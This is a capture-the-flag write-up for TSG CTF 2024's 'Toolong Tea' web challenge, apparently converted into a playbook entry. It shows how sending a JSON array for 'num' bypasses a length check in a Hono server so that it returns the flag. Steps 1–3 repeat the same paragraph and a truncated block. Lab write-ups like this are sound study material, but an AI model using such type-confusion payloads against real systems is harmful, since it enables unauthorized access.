---
id: challenge-toolong-tea-511818
name: Toolong Tea
description: Solved by: @siunam 143 solves / 100 points Author: @fabon Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆
category: web
triggers: [toolong tea, general, tsg ctf 2024, toolong, tea]
tools: [burpsuite, file]
artifacts: [.gz, .yaml, .json]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-16a2275519b1
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Toolong Tea

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-16a2275519b1.json` (`TECH-A7D0F74213676812`)
**Source validation:** `imported`

## When to use

- Toolong Tea
- general
- TSG CTF 2024

## Steps

### 1. Enumeration

Index page: In here, we can submit a number. Let's try it! Burp Suite HTTP history: When we clicked the "submit" button, it'll send a POST request to / with a JSON object: After that, the server respond "Please send 65536". Let's try to submit number 65536! Response: Hmm... "Too long!"? To have a better understanding in this web application, we'll need to read its source code. In this challenge, we can download a file: After reading the source code a little bit, we can have the following finding Documented artifact: { "num":"123" }

**Expected:** POST / HTTP/1.1 Host: {target_ip}:4932 Content-Type: application/json Content-Length: 15 {"num":"65536"} ... HTTP/1.1 200 OK [...] Too long! ... import { Hono } from "hono"; const flag = process.env.FLAG ?? "<REDACTED_FLAG>"; const app = new Hono(); [...] app.post("/", async (c) => { try { const { num } = await c.req.json(); if (num.length === 3 && [...num].every((d) => /\d/.test(d))) { const i = parseInt(num, 10); if (i === 65536) { return c.text(`Congratulations! ${flag}`); } return c.text("Pl

### 2. Enumeration (command 2)

Index page: In here, we can submit a number. Let's try it! Burp Suite HTTP history: When we clicked the "submit" button, it'll send a POST request to / with a JSON object: After that, the server respond "Please send 65536". Let's try to submit number 65536! Response: Hmm... "Too long!"? To have a better understanding in this web application, we'll need to read its source code. In this challenge, we can download a file: After reading the source code a little bit, we can have the following finding

```bash
┌[siunam♥Mercury]-(~/ctf/TSG-CTF-2024/Web/Toolong-Tea)-[2024.12.14|15:30:58(HKT)]
└> file toolong_tea.tar.gz
toolong_tea.tar.gz: gzip compressed data, from Unix, original size modulo 2^32 20480
┌[siunam♥Mercury]-(~/ctf/TSG-CTF-2024/Web/Toolong-Tea)-[2024.12.14|15:30:59(HKT)]
└> tar xvzf toolong_tea.tar.gz
toolong_tea/
toolong_tea/Dockerfile
toolong_tea/compose.yaml
toolong_tea/package-lock.json
toolong_tea/package.json
toolong_tea/public/
toolong_tea/public/index.html
toolong_tea/public/main.js
toolong_tea/server.js
```

**Expected:** POST / HTTP/1.1 Host: {target_ip}:4932 Content-Type: application/json Content-Length: 15 {"num":"65536"} ... HTTP/1.1 200 OK [...] Too long! ... import { Hono } from "hono"; const flag = process.env.FLAG ?? "<REDACTED_FLAG>"; const app = new Hono(); [...] app.post("/", async (c) => { try { const { num } = await c.req.json(); if (num.length === 3 && [...num].every((d) => /\d/.test(d))) { const i = parseInt(num, 10); if (i === 65536) { return c.text(`Congratulations! ${flag}`); } return c.text("Pl

### 3. Enumeration (command 3)

Index page: In here, we can submit a number. Let's try it! Burp Suite HTTP history: When we clicked the "submit" button, it'll send a POST request to / with a JSON object: After that, the server respond "Please send 65536". Let's try to submit number 65536! Response: Hmm... "Too long!"? To have a better understanding in this web application, we'll need to read its source code. In this challenge, we can download a file: After reading the source code a little bit, we can have the following finding Documented artifact: { "num":[ "123", "456", "789" ] }

**Expected:** POST / HTTP/1.1 Host: {target_ip}:4932 Content-Type: application/json Content-Length: 15 {"num":"65536"} ... HTTP/1.1 200 OK [...] Too long! ... import { Hono } from "hono"; const flag = process.env.FLAG ?? "<REDACTED_FLAG>"; const app = new Hono(); [...] app.post("/", async (c) => { try { const { num } = await c.req.json(); if (num.length === 3 && [...num].every((d) => /\d/.test(d))) { const i = parseInt(num, 10); if (i === 65536) { return c.text(`Congratulations! ${flag}`); } return c.text("Pl

### 4. Exploitation

Armed with the above information, we can send the following POST request to get the flag! Response: Flag: <REDACTED_FLAG> Documented artifact: POST / HTTP/1.1 Host: {target_ip}:4932 Content-Type: application/json Content-Length: 73 { "num":[ "65536", "456", "789" ] }

**Expected:** HTTP/1.1 200 OK [...] Congratulations! <REDACTED_FLAG>

## Placeholders to review

`TSG`, `HKT`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
